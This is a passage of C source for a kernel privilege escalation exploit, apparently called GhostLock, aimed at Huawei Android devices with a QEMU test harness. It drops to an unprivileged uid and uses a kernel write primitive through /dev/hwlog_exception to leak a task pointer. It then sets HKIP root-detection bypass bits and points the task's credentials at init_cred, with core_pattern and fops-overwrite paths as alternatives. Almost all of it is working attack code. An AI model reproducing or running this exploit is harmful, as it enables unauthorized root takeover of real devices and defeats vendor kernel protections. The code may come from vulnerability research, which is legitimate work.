    if (gl_ksym("random_table", &g_gl_random_table) != 0)
        printf("[gl] random_table lookup failed\n");
    printf("[gl] random_table=%#llx bootid_slot=%#llx\n",
           (unsigned long long)g_gl_random_table,
           (unsigned long long)(g_gl_random_table + GL_BOOTID_SLOT));
    printf("[gl] ashmem_misc=%#llx core_pattern=%#llx\n",
           (unsigned long long)g_gl_ashmem_misc,
           (unsigned long long)g_gl_core_pattern);

    {
        int in = open("/exploit", O_RDONLY), out = -1;
        if (in >= 0) {
            out = open("/tmp/h", O_WRONLY | O_CREAT | O_TRUNC, 0755);
            if (out >= 0) {
                char b[65536];
                ssize_t n;
                while ((n = read(in, b, sizeof(b))) > 0) {
                    if (write(out, b, (size_t)n) != n)
                        break;
                }
                close(out);
                chmod("/tmp/h", 0755);
            }
            close(in);
        }
        printf("[gl] helper staged: %s\n", access("/tmp/h", X_OK) == 0 ? "ok" : "FAILED");
    }

    /* The carrier only ever WRITES to this node, and on the device it is
     * crw-rw--w- root:log -- the shell user is in group log, so it may write
     * but not read.  open(O_RDWR) would be refused with EACCES there, so try
     * write-only first and fall back to read-write for the QEMU harness. */
    int hwfd = open("/dev/hwlog_exception", O_WRONLY);
    if (hwfd < 0)
        hwfd = open("/dev/hwlog_exception", O_RDWR);
    printf("[gl] hwlog fd=%d errno=%d\n", hwfd, errno);
    fflush(stdout);

    /* From here on we are the attacker: uid 2000, no capabilities. */
    if (setresgid(2000, 2000, 2000) != 0 || setresuid(2000, 2000, 2000) != 0)
        printf("[gl] uid drop failed: %s\n", strerror(errno));
    printf("[gl] now uid=%d euid=%d\n", (int)getuid(), (int)geteuid());
    fflush(stdout);

    gl_dump_bootid("before");

    int wok = -1;

#ifdef GL_CHAIN_PROBE
    /* Constant-free proof that the device chain works.
     *
     * The leaked live child's mm_struct is a heap address we already know, and
     * mm_struct.start_stack (+0x120 in this build) is printed as field 28 of
     * /proc/<pid>/stat in decimal.  So one pointer write of a value we know
     * (the reclaimed page S) into that field, followed by reading the stat
     * file back, is an end-to-end test of groom + carrier + write primitive
     * that needs NO static symbol and no build constant.
     *
     * The only side effect is that child's start_stack. */
    if (g_gl_mm_b && hwfd >= 0) {
        char sp[64];
        int sf;
        long unsigned before = 0, after = 0;

        snprintf(sp, sizeof(sp), "/proc/%d/stat", g_gl_pid_b);
        sf = open(sp, O_RDONLY | O_CLOEXEC);
        if (sf < 0)
            printf("[probe] open %s failed errno=%d\n", sp, errno);
        else
            printf("[probe] opened %s\n", sp);
        if (sf >= 0) {
            char sb[1024];
            ssize_t sn = read(sf, sb, sizeof(sb) - 1);
            close(sf);
            if (sn > 0) {
                sb[sn] = 0;
                printf("[probe] stat(%d) bytes=%zd tail: %.200s\n",
                       g_gl_pid_b, sn, sb);
                char *p2 = strrchr(sb, ')');
                int field = 3;
                if (p2) {
                    char *tok = strtok(p2 + 1, " ");
                    while (tok && field < 23) {
                        tok = strtok(NULL, " ");
                        field++;
                    }
                    if (tok)
                        before = strtoul(tok, NULL, 10);
                    else
                        printf("[probe] field 26 missing; stat tail: %.120s\n",
                               p2);
                }
            }
        }
        if (!before)
            printf("[probe] start_code readback got 0 (pid %d alive? %d)\n",
                   g_gl_pid_b, kill(g_gl_pid_b, 0) == 0);
        printf("[probe] mm_b=%#llx S=%#llx start_stack(before)=%#lx\n",
               (unsigned long long)g_gl_mm_b,
               (unsigned long long)target_page, before);
        fflush(stdout);

        /* start_code (mm+0xF0) rather than start_stack: on the QEMU guest the
         * forked child's start_stack comes out 0, while start_code is always a
         * real address for an exec'd image, and /proc/<pid>/stat prints it as
         * field 26. */
        /* total_vm (mm+0xB8): /proc/<pid>/stat prints it as field 23 (vsize =
         * total_vm << PAGE_SHIFT), and it is a large nonzero number for any
         * process, unlike start_code/start_stack/arg_start which the guest's
         * forked child reports as 0 or 1 (see the stat dump in
         * work/logs/gl-probeq-r5.log).  Writing a kernel pointer there makes
         * vsize an unmistakable value. */
#ifdef GL_SCHED_CAPTURE
        wok = gl_write(g_gl_page.locks[0], g_gl_page.task,
                       target_page + 0x2000, target_page + 0x2040, hwfd, 1);
#else
        wok = gl_write(g_gl_page.locks[0], g_gl_page.task,
                       g_gl_mm_b + 0xB8 /* total_vm */, target_page,
                       hwfd, 1);
#endif
        printf("[probe] write rc=%d\n", wok);
        fflush(stdout);
#ifdef GL_CAPTURE_OWNER
        {
            uint64_t owner = 0;
#ifdef GL_CAPTURE_XATTR
            capture_xattr_diff(g_xattr_payload, XATTR_PAYLOAD);
#endif
            capture_diff(g_xattr_payload, SPRAY_BYTES);
            if (capture_owner(&owner) == 0)
                printf("[capture] G=%#llx (use for the priority oracle)\n",
                       (unsigned long long)owner);
            fflush(stdout);
        }
#endif

        sf = open(sp, O_RDONLY | O_CLOEXEC);
        if (sf >= 0) {
            char sb[1024];
            ssize_t sn = read(sf, sb, sizeof(sb) - 1);
            close(sf);
            if (sn > 0) {
                sb[sn] = 0;
                char *p2 = strrchr(sb, ')');
                int field = 3;
                if (p2) {
                    char *tok = strtok(p2 + 1, " ");
                    while (tok && field < 23) {
                        tok = strtok(NULL, " ");
                        field++;
                    }
                    if (tok)
                        after = strtoul(tok, NULL, 10);
                }
            }
        }
        printf("[probe] vsize(after)=%#lx expect=%#lx  %s\n", after,
               (unsigned long)(target_page << 12),
               after == ((unsigned long long)target_page << 12)
                   ? "WRITE-LANDED" : "no-change");
        fflush(stdout);
    }
#endif

#ifdef GL_CHAIN_CRED
    /* Three pointer writes, no function pointer anywhere and, apart from
     * random_table, no static data symbol:
     *   1. point the boot_id sysctl's data pointer at mm->owner, then read
     *      /proc/sys/kernel/random/boot_id to learn task;
     *   2+3. point task->real_cred and task->cred at init_cred.
     * Each write uses its own (fake lock, fake top waiter) pair, because the
     * walk dequeues the waiter and clears its rb node. */
    /* Second leak: the mm we reclaimed belongs to the leaker that the groom had
     * to kill, so its mm->owner is a dead task_struct and pointing that task's
     * cred at init_cred would change nothing.  Fork a NEW leaker now -- after
     * the discard, so its mm cannot land in the slab we just freed -- let it
     * leak, and leave it parked and alive.  Its mm->owner is a valid task, and
     * that task is the one whose creds we will redirect. */
    uint64_t mm_b = g_gl_mm_b;

    if (mm_b && hwfd >= 0 && g_gl_random_table && g_gl_init_cred) {
        wok = gl_write(g_gl_page.locks[0], g_gl_page.task,
                       g_gl_random_table + GL_BOOTID_SLOT,
                       mm_b + 0x318, hwfd, 1);
        printf("[gl] write1 (read mm->owner) rc=%d\n", wok);
        fflush(stdout);
        uint64_t task = 0;
        /* Print what boot_id now reads, so "the write did not land" and "the
         * value read is not a task pointer" can be told apart. */
        {
            char b[64];
            int bf = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
            if (bf >= 0) {
                ssize_t bn = read(bf, b, sizeof(b) - 1);
                close(bf);
                if (bn > 0) {
                    b[bn] = '\0';
                    printf("[gl] boot_id after write1: %s", b);
                    fflush(stdout);
                }
            }
        }
        if (wok == 0 && bootid_first_qword(&task) == 0 && task >= 0xffff000000000000ull) {
            printf("[gl] mm->owner = %#llx\n", (unsigned long long)task);
            fflush(stdout);
            /* Set our bit in hkip_uid_root_bits instead of clearing pid.
             *
             * Huawei's HKIP runs hkip_check_uid_root() (drivers/hisi/hhee/hkip/
             * critdata.c:57-77) on cred checks: a task whose uids are root gets
             * pr_alert("UID root escalation!") and force_sig(SIGKILL).  The
             * first thing it does is
             *
             *     hkip_get_current_bit(hkip_uid_root_bits, true)
             *
             * and hkip_get_bit() is simply bits[pos/8] >> (pos % 8) (include/
             * linux/hisi/hkip.h).  The array is a page-aligned .bss object that
             * kallsyms lists, so one pointer write can set the bit for this pid.
             *
             * The write primitive stores an 8-byte *pointer value*, so the
             * address is chosen five bytes below our bit: byte 5 of any kernel
             * pointer is 0xff, i.e. bits 40..47 are all set, and our bit lands
             * on one of them.  The collateral store lands in the zero page,
             * which is where the read oracle already writes anyway.
             *
             * Clearing task->pid would be the documented bypass, but a 0 value
             * is unusable here: pc == 0 makes __rb_change_child() write the
             * target into the fake lock's rb_root, and the chain's following
             * rt_mutex_enqueue() then walks that target as an rb node and faults
             * (measured: gl-cred-r31 crashed at address 0x53). */
            int rp = -1;
            {
                uint64_t bits = 0;
                if (gl_ksym("hkip_uid_root_bits", &bits) == 0 && g_gl_zero) {
                    long pid = (long)g_gl_pid_b;
                    long byte = pid / 8;
                    if (byte >= 5) {
                        rp = gl_write(g_gl_page.locks[1], g_gl_page.task,
                                      bits + (uint64_t)(byte - 5), g_gl_zero,
                                      hwfd, 1);
                        printf("[gl] hkip bit: bits=%#llx pid=%ld write@%#llx rc=%d\n",
                               (unsigned long long)bits, pid,
                               (unsigned long long)(bits + byte - 5), rp);
                    } else {
                        printf("[gl] hkip bit: pid %ld too small\n", pid);
                    }
                } else {
                    printf("[gl] hkip bit: symbol not found\n");
                }
                fflush(stdout);
            }
            /* Same for the GID half: hkip_check_xid_root() calls
             * hkip_check_gid_root() as well, and init_cred has gid 0.
             * Measured on gl-cred-r33: the uid bit alone produced
             * "GID root escalation!" and the task was killed again. */
            int rg = -1;
            {
                uint64_t gbits = 0;
                if (gl_ksym("hkip_gid_root_bits", &gbits) == 0 && g_gl_zero) {
                    long pid = (long)g_gl_pid_b;
                    long byte = pid / 8;
                    if (byte >= 5) {
                        rg = gl_write(g_gl_page.locks[2], g_gl_page.task,
                                      gbits + (uint64_t)(byte - 5), g_gl_zero,
                                      hwfd, 1);
                        printf("[gl] hkip gid bit: bits=%#llx rc=%d\n",
                               (unsigned long long)gbits, rg);
                    }
                } else {
                    printf("[gl] hkip gid bit: symbol not found\n");
                }
                fflush(stdout);
            }
            int r2 = gl_write(g_gl_page.locks[3], g_gl_page.task,
                              task + 0x8a0, g_gl_init_cred, hwfd, 1);
            int r3 = gl_write(g_gl_page.locks[4], g_gl_page.task,
                              task + 0x8a8, g_gl_init_cred, hwfd, 1);
            printf("[gl] write2/3 rc=%d/%d\n", r2, r3);
            fflush(stdout);
            printf("[gl] RESULT: uid=%d euid=%d\n", (int)getuid(),
                   (int)geteuid());
            if (rp == 0 && rg == 0 && r2 == 0 && r3 == 0 && g_gl_pid_b > 0) {
                if (g_gl_sh2)
                    __atomic_store_n(&g_gl_sh2->state, 2, __ATOMIC_RELEASE);
                /* Wait for the child to actually create the file.  A fixed
                 * sleep is not enough: the parent's exit delivers the child's
                 * PR_SET_PDEATHSIG, and killing it in the middle of open()
                 * was exactly what gl-cred-r28/r29 showed -- MARK_UID0 printed
                 * from uid 0, but no "[proof] open ..." line ever appeared. */
                for (int w = 0; w < 40; w++) {
                    if (access("/tmp/proof-uid0.txt", R_OK) == 0 ||
                        access("/proof-uid0.txt", R_OK) == 0)
                        break;
                    usleep(100000);
                }
                int pf = open("/proof-uid0.txt", O_RDONLY | O_CLOEXEC);
                if (pf < 0)
                    pf = open("/tmp/proof-uid0.txt", O_RDONLY | O_CLOEXEC);
                if (pf >= 0) {
                    char pb[256];
                    ssize_t pn = read(pf, pb, sizeof(pb) - 1);
                    close(pf);
                    if (pn > 0) {
                        pb[pn] = '\0';
                        printf("[gl] PROOF: %s", pb);
                        fflush(stdout);
                    }
                } else {
                    printf("[gl] proof file not found (errno=%d)\n", errno);
                    fflush(stdout);
                }
            }
            /* The escalated task is the parked child, not us, so read its
             * creds back through /proc -- that is the world-readable proof. */
            if (g_gl_pid_b > 0) {
                char path[64], buf[4096];
                int f = -1;
                snprintf(path, sizeof(path), "/proc/%d/status",
                         g_gl_pid_b);
                f = open(path, O_RDONLY | O_CLOEXEC);
                if (f >= 0) {
                    ssize_t rn = read(f, buf, sizeof(buf) - 1);
                    close(f);
                    if (rn > 0) {
                        buf[rn] = '\0';
                        char *u = strstr(buf, "Uid:");
                        char *c = strstr(buf, "CapEff:");
                        printf("[gl] child status: %s", u ? u : "(no Uid:)");
                        if (c)
                            printf("[gl] child status: %s", c);
                    }
                }
                fflush(stdout);
            }
        } else {
            printf("[gl] write1 failed or owner unreadable\n");
        }
        fflush(stdout);
    }
#elif defined(GL_CHAIN_ORACLE)
    /* One pointer write, no function pointer anywhere: point the boot_id
     * sysctl at the always-zero page.  If the read oracle works, boot_id then
     * reads 16 zero bytes and prints 00000000-0000-...0. */
    if (hwfd >= 0 && g_gl_random_table && g_gl_zero)
        wok = gl_write(g_gl_page.lock, g_gl_page.task,
                       g_gl_random_table + GL_BOOTID_SLOT, g_gl_zero, hwfd, 1);
#elif !defined(GL_CHAIN_PROBE)
    if (hwfd >= 0)
        wok = gl_write(g_gl_page.lock, g_gl_page.task,
                       g_gl_ashmem_misc + 0x10 /* miscdevice.fops */,
                       g_gl_page.fops, hwfd, 1);
#endif
    printf("[gl] write stage rc=%d\n", wok);
    fflush(stdout);

#if defined(GL_CHAIN_ORACLE) && !defined(GL_CHAIN_CRED)
    gl_dump_bootid("after");
    printf("[gl] RESULT: oracle mode, escalation skipped\n");
    fflush(stdout);
    sleep(5);
    (void)target_page;
#endif

    int esc = -1;
#ifndef GL_CHAIN_ORACLE
    if (wok == 0)
        esc = gl_escalate(g_gl_core_pattern, g_gl_gadget, "/tmp/h", 1);
#endif
    printf("[gl] escalate rc=%d\n", esc);
    fflush(stdout);
    if (wok == 0 && esc == 0)
        printf("[gl] RESULT: uid 2000 -> uid 0 via GhostLock + core_pattern\n");

    /* The kpageflags-based verdict was removed: KPF_SLAB is always 0 on this
     * kernel, so it cannot distinguish "reclaimed by our spray" from "taken by
     * an unrelated mm_struct".  Page contents (the marker) are the real
     * witness and are checked from outside the guest. */
    printf("[reclaim] mm slabs %ld -> %ld -> %ld; dma slabs %ld -> %ld -> %ld; prefill=%d burst=%d\n",
           mm_before_free, mm_mid_free, mm_after_free,
           dma_before, dma_prefilled, dma_after_burst,
           prefill_sends, burst_sends);
    g_reclaim_mm = shared->mm;
    g_reclaim_page_va = target_page;
    g_reclaim_page_struct = page_struct_for(target_page);
    g_reclaim_marker = *(uint64_t *)aligned_payload;
    g_reclaim_hold = 1;
    printf("RECLAIM_HOLD mm=%#llx page=%#llx marker=%#llx objects=8\n",
           (unsigned long long)shared->mm,
           (unsigned long long)target_page,
           (unsigned long long)*(uint64_t *)payload);
    printf("[probe] pausing %d seconds for host-side GDB inspection\n",
           POST_FREE_HOLD_SECONDS);
    sleep(POST_FREE_HOLD_SECONDS);

    /* Teardown after the verification window.  The seed processes have been
     * kept alive on purpose (they hold the node partial list up); reap them now
     * that the reclaim has been observed. */
    close_process_fds(held, held_count - 1);
    close_process_fds(post, objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    kill_processes(post, objects_per_slab);
    kill_processes(seeds, SEED_SLABS * objects_per_slab);
    close_process_fds(held + held_count - 1, 1);
    close(boundary.mem_fd);
    close_all_sockets();
    free(payload);
    free(seeds);
    free(post);
    free(pre);
    free(held);
    munmap(shared, PAGE_SIZE_BYTES);
    return burst_sends == SPRAY_SOCKS ? 0 : 1;

fail_with_leak:
    /* held_count is 0 when the leak itself failed, and passing (size_t)-1 to
     * kill_processes() walks a huge array -- that is the SIGSEGV seen on the
     * device after "KernelSnitch failed" (work/logs/dev-probe-r1.log). */
    kill_processes(held, held_count > 0 ? held_count - 1 : 0);
    if (leak.pid > 0) {
        kill(leak.pid, SIGKILL);
        waitpid(leak.pid, NULL, 0);
    }
    close(leak.mem_fd);
fail_grooming:
    if (pre) {
        kill_processes(pre, pre_count);
        close_process_fds(pre, pre_count);
    }
    if (post) {
        kill_processes(post, objects_per_slab);
        close_process_fds(post, objects_per_slab);
    }
    if (seeds) {
        kill_processes(seeds, SEED_SLABS * objects_per_slab);
        close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    }
    if (shared != MAP_FAILED)
        munmap(shared, PAGE_SIZE_BYTES);
    free(payload);
fail_before_leak:
    kill_processes(held, held_count);
    close_process_fds(held, held_count);
    if (boundary.pid > 0) {
        kill(boundary.pid, SIGKILL);
        waitpid(boundary.pid, NULL, 0);
    }
    if (boundary.mem_fd >= 0)
        close(boundary.mem_fd);
    close_all_sockets();
    free(held);
    return 1;

fail_after_leak:
    close(leak.mem_fd);
    close_process_fds(held, held_count - 1);
    close_process_fds(post, objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    close_all_sockets();
    free(payload);
    free(seeds);
    free(post);
    free(pre);
    free(held);
    munmap(shared, PAGE_SIZE_BYTES);
    return 1;
}
